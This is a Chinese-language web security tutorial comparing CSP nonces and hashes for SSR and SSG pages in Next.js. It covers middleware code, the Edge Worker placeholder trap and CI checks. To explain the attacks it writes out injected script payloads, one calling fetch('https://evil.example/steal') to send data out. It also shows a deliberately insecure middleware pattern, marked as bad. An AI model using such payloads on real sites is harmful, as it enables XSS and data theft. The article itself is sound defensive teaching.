---
title: "CSP Nonce 與 Hash：為什麼 SSR 與 SSG 需要不同的安全架構"
---

**你會學到：** CSP nonce 與 CSP hash 的本質差異、為什麼 SSR（Server-Side Rendering，伺服器端渲染）與 SSG（Static Site Generation，靜態網站產生）無法共用同一套 CSP 機制、在 Edge Worker 裡用佔位符替換 nonce 為什麼會把 CDN 變成攻擊者的「簽章預言機」、正式 SaaS 採用的雙軌架構，以及如何在 CI 驗證兩條軌道。

當團隊把 [Strict CSP](/blog/strict-csp-vs-allowlists) 導入 Next.js 或現代全端應用時，很快會撞上一道意料之外的架構高牆：啟用每次請求重新產生的 **nonce**（「只用一次的加密隨機數」）會強迫*每一個頁面*都改走動態伺服器渲染（SSR），直接讓靜態產生（SSG）失效，也讓 CDN（Content Delivery Network，內容傳遞網路）無法在邊緣節點快取 HTML。

想同時保住公開頁面的極速載入與登入後頁面的嚴格防護，必須先看懂 **nonce** 與 **hash** 到底向瀏覽器證明了什麼。

## 一張表看懂核心差異

兩種機制都符合 Google Strict CSP 模型與 OWASP ASVS（Application Security Verification Standard，應用程式安全驗證標準）對腳本執行的控制要求，但驗證的對象截然不同：

| 比較維度 | Nonce-based Strict CSP | Hash-based Strict CSP |
| --- | --- | --- |
| 瀏覽器檢查什麼 | `<script nonce="...">` 上的**標籤**是否與回應標頭的隨機 token 一致 | `<script>...</script>` 裡精確的**位元組內容**算出的 SHA-256 摘要是否存在於標頭 |
| CDN 能否快取 HTML？ | **不行。**跨請求重用 nonce 會直接摧毀其安全性 | **可以。**腳本內容與 SHA-256 摘要都在建置時期固定 |
| Inline 腳本資料能否因人而異？ | **可以。**只要伺服器幫這次請求貼上同一個 nonce 即可 | **不行。**只要改動一個字元，SHA-256 雜湊就會立刻失效 |
| 攻擊者繞過條件 | 預測、竊取或重用仍在有效期內的 nonce | 攻破 SHA-256 抗碰撞性（計算上不可行） |
| 最適合的路由 | 動態 SSR 應用頁面（`/projects/*`、`/invoices/*`、`/settings/*`） | 靜態 SSG／CDN 快取公開頁面（`/`、`/pricing`、`/docs/*`） |

## 流程 1：SSR + 每次請求產生 Nonce（安全）

在動態 SSR 請求中，安全邊界建立在**時間差與不可預測性**之上。攻擊者必須在受害者發起請求*之前*就先把 [XSS](/blog/xss-from-first-principles) payload 準備好（例如寫進 PostgreSQL 的惡意專案標題）；而你的伺服器是在收到請求的*當下*，於受信任的伺服器記憶體內產生全新 nonce：

![SSR with per-request CSP nonce flow](diagram:csp-ssr-nonce-flow)

因為組裝 HTML 時攻擊者無法讀取伺服器記憶體裡的 `nonce` 變數，任何被注入的 `<script>` 標籤都拿不到相符的 `nonce="..."` 屬性，瀏覽器會直接靜默攔截。

### 具體的壞寫法與正確寫法

Google Strict CSP 規範要求 nonce 至少具備 **128 bits 的加密熵值**，必須由 CSPRNG（Cryptographically Secure Pseudo-Random Number Generator，加密安全偽隨機數產生器）針對*每一次 HTTP 回應*獨立產生，並搭配 `Cache-Control: private, no-store`：

```ts
// 壞例子：使用可預測的亂數、跨請求重用，還開放 CDN 公開快取
const STATIC_NONCE = Math.random().toString(36).slice(2);
export function middleware() {
  const res = NextResponse.next();
  res.headers.set('Content-Security-Policy', `script-src 'nonce-${STATIC_NONCE}' 'strict-dynamic'`);
  res.headers.set('Cache-Control', 'public, s-maxage=300'); // 所有人都拿到同一組 nonce！
  return res;
}
```

```ts
// 正確寫法：每次請求用 CSPRNG 產生 128-bit nonce，並禁止共享快取
import crypto from 'node:crypto';
import { NextResponse, type NextRequest } from 'next/server';

export function middleware(req: NextRequest) {
  const nonce = crypto.randomBytes(16).toString('base64');
  const csp = [
    "default-src 'self'",
    `script-src 'nonce-${nonce}' 'strict-dynamic'`,
    "object-src 'none'",
    "base-uri 'self'",
    "frame-ancestors 'none'",
  ].join('; ');

  const headers = new Headers(req.headers);
  headers.set('x-nonce', nonce);

  const res = NextResponse.next({ request: { headers } });
  res.headers.set('Content-Security-Policy', csp);
  res.headers.set('Cache-Control', 'private, no-store');
  return res;
}
```

### 當 Nonce 被快取或重用時的攻擊手法

- **目標對象：** 任何造訪被 CDN 快取或重用 nonce 路由的使用者。
- **攻擊方式：** 攻擊者先自行載入 `/projects/demo`，直接從快取 HTML 裡讀出 `nonce="R9k2xP7q..."`，接著透過反射型查詢參數或留言欄位注入 `<script nonce="R9k2xP7q...">fetch('https://evil.example/steal')</script>`。
- **造成的後果：** 瀏覽器看到完全相符的有效 nonce，照單全收執行惡意腳本，Strict CSP 形同虛設。

## 流程 2：Edge Worker 佔位符替換陷阱

很多團隊為了保留 SSG 速度、又想全站統一用 nonce，會想到一個看似聰明卻極度危險的折衷做法：在建置時期把固定佔位符（例如 `nonce="__NONCE__"`）寫進靜態 HTML 並交給 CDN 快取，每次請求時再由 Cloudflare Worker 或 AWS Lambda@Edge 把 `__NONCE__` 替換成當次隨機 nonce。

看看一旦該頁面混入任何 HTML 注入或 XSS 漏洞時，資料流會發生什麼事：

![Edge Worker nonce placeholder replacement trap turning the CDN into a signing oracle](diagram:csp-edge-placeholder-trap)

- **目標對象：** 任何造訪經過該 Edge Worker 重寫頁面的使用者。
- **攻擊方式：** 攻擊者根本不需要猜隨機 nonce——他們只要注入 `<script nonce="__NONCE__">evil()</script>`（或利用會幫*每一個* `<script>` 補上 nonce 的 Worker）。當 Edge Worker 執行 `html.replaceAll('nonce="__NONCE__"', ...)` 時，會順手幫攻擊者的惡意腳本蓋上當次合法的隨機 nonce。
- **造成的後果：** 你的 CDN 邊緣層直接退化成攻擊者的**簽章預言機（signing oracle）**，親手替惡意程式碼背書放行。

```ts
// 壞例子：快取後的 Edge Worker 盲目替換佔位符
const freshNonce = crypto.randomUUID();
const rewrittenHtml = cachedHtml.replaceAll('nonce="__NONCE__"', `nonce="${freshNonce}"`);
```

> [!WARNING] 為什麼佔位符替換會徹底失效
> 站在快取之後的 Worker 無法區分哪些 `<script>` 來自你的原始建置產物、哪些是被注入的惡意 HTML。只要頁面有任何機會反映網址參數、cookie 或資料庫／CMS 內容，絕不可使用佔位符替換模式。

## 流程 3：SSG + Hash-based Strict CSP（業界標準）

對於需要 CDN 邊緣快取的靜態頁面，請改用 **SHA-256 內容雜湊（hash）** 取代 nonce。建置流程會針對每段合法 inline `<script>` 裡精確的 UTF-8 位元組算出 SHA-256 摘要，並寫入靜態的 `Content-Security-Policy` 標頭：

![SSG with hash-based Strict CSP flow at build time and browser runtime](diagram:csp-ssg-hash-flow)

即使 HTTP 標頭裡的 SHA-256 雜湊完全公開，密碼學上的抗原像性（preimage resistance）也能確保攻擊者無法偽造出另一段產生相同摘要的惡意腳本。

```ts
// 建置期腳本：替每段靜態 inline script 計算精確的 SHA-256 摘要
import crypto from 'node:crypto';

function cspHash(scriptContent: string): string {
  const digest = crypto.createHash('sha256').update(scriptContent, 'utf8').digest('base64');
  return `'sha256-${digest}'`;
}

// CDN 邊緣快取直接回傳的靜態標頭：
// Content-Security-Policy: default-src 'self'; script-src 'sha256-47DEQpj8HBSa...' 'strict-dynamic'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
// Cache-Control: public, max-age=0, s-maxage=86400, stale-while-revalidate=604800
```

實務上有一個瀏覽器相容性細節要注意：透過 Subresource Integrity（SRI）直接對外部 `<script src="/_next/static/...">` 做 CSP hash 驗證在現代 Chromium 與 Firefox 可行，但 Safari 對外部腳本 CSP hash 的支援歷來較慢。因此 Google Strict CSP 指南建議採用**一小段帶 hash 的 inline loader 腳本**搭配 `'strict-dynamic'`——瀏覽器先驗證這段 inline loader 的 SHA-256 hash，接著由 `'strict-dynamic'` 自動信任它動態載入的打包 chunk。

## 實務取捨與雙軌架構

選擇 nonce 還是 hash 不只是安全議題，更直接牽動延遲、運算成本與路由設計：

- **SSR + Nonce 的取捨：** 每次瀏覽都會打回源站（提高 TTFB，即 Time to First Byte，並增加伺服器算力成本），且無法共享 CDN HTML 快取；換來的是能安全渲染個人化租戶資料（`tenant_id`、`/invoices/*`、`/projects/*`），絕不發生跨使用者快取外洩。
- **SSG + Hash 的取捨：** CDN 邊緣節點可在 50 ms 內回應且源站負載趨近於零，但 HTML 必須 **100% 匿名**——不可呼叫 `getSession()`、不可把依據 cookie 切換的語系烤進 HTML（語系應放在網址路徑如 `/en/` 與 `/zh-TW/`，兼顧乾淨的 CDN 快取鍵與 SEO `hreflang`），且建置流程必須在 inline 腳本變動時自動重算雜湊。

在正式 Next.js SaaS 應用裡，標準做法是拆成**雙軌架構**：

1. **公開靜態軌道（SSG／CDN 邊緣快取）：** 首頁、定價與文件採用 **Hash-based Strict CSP**，搭配 `Cache-Control: public, s-maxage=86400`。
2. **已登入應用軌道（SSR／繞過快取）：** `/projects/*`、`/invoices/*`、`/settings/*` 每次請求動態渲染，採用 **Nonce-based Strict CSP**，搭配 `Cache-Control: private, no-store`。

規模更大的團隊往往會再往前一步，把行銷官網與主應用拆成獨立子網域（`example.com` 與 `app.example.com`），讓 session cookie、快取規則與 CSP 策略徹底隔離、永不共用路由樹。

## 在 CI 自動驗證 Nonce 與 Hash CSP

在 CI 流程加上兩項自動化檢查，避免未來的路由調整悄悄讓 CSP 降級或把 nonce 放進快取：

- **Nonce 唯一性與禁快取測試（HTTP 整合測試）：** 連續對 `/projects` 發送兩次請求，斷言兩次標頭都包含 `script-src 'nonce-...` 且 `nonceA !== nonceB`、解碼後至少有 16 位元組隨機熵值，且 `Cache-Control` 包含 `no-store`。
- **靜態 Hash 與零違規測試（Playwright）：** 走訪公開 SSG 路由（`/`、`/pricing`），斷言瀏覽器觸發零次 `securitypolicyviolation` 事件、`script-src` 包含 `'sha256-...'`（且**不含** `'nonce-'`），並確認 `Cache-Control` 允許公開快取且沒有回傳任何 `Set-Cookie`。

> [!PRINCIPLE] 核心原則
> 動態 SSR 頁面使用 Nonce-based Strict CSP，靜態 CDN 快取頁面使用 Hash-based Strict CSP。永遠不要快取 nonce、永遠不要讓邊緣腳本盲目替 HTML 蓋上 nonce，並把匿名公開路由與已登入 SSR 路由徹底分離。
